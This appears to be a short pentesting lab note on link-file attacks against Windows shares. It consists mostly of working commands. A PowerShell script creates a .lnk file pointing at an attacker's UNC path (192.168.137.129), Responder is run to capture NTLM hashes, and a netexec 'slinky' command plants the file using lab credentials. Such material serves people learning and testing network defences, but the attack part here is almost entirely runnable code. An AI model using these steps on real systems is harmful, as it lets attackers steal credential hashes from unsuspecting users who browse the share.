# Link File Attacks

Placing a malicious file in a shared folder using powershell. If we have responder and the file is trigger we are able to capture a hash. 

```powershell
#done with powershell administrator
$objShell = New-Object -ComObject WScript.shell
$lnk = $objShell.CreateShortcut("C:\test.lnk")
$lnk.TargetPath = "\\192.168.137.129\@test.png"
$lnk.WindowStyle = 1
$lnk.IconLocation = "%windir%\system32\shell32.dll, 3"
$lnk.Description = "Test"
$lnk.HotKey = "Ctrl+Alt+T"
$lnk.Save()
```

If using powershell it should be done in an elevated powershell. File can be name with an @ symbol for it to be shown at the top of the screen. This file should be in the share folder.

Run sudo responder:

```bash
sudo responder -I eth0 -dPv
```

Tool netexec 

```bash
netexec smb 192.168.137.137 -d marvel.local -u fcastle -p Password1 -M slinky -o NAME=test SERVER=192.168.137.129
```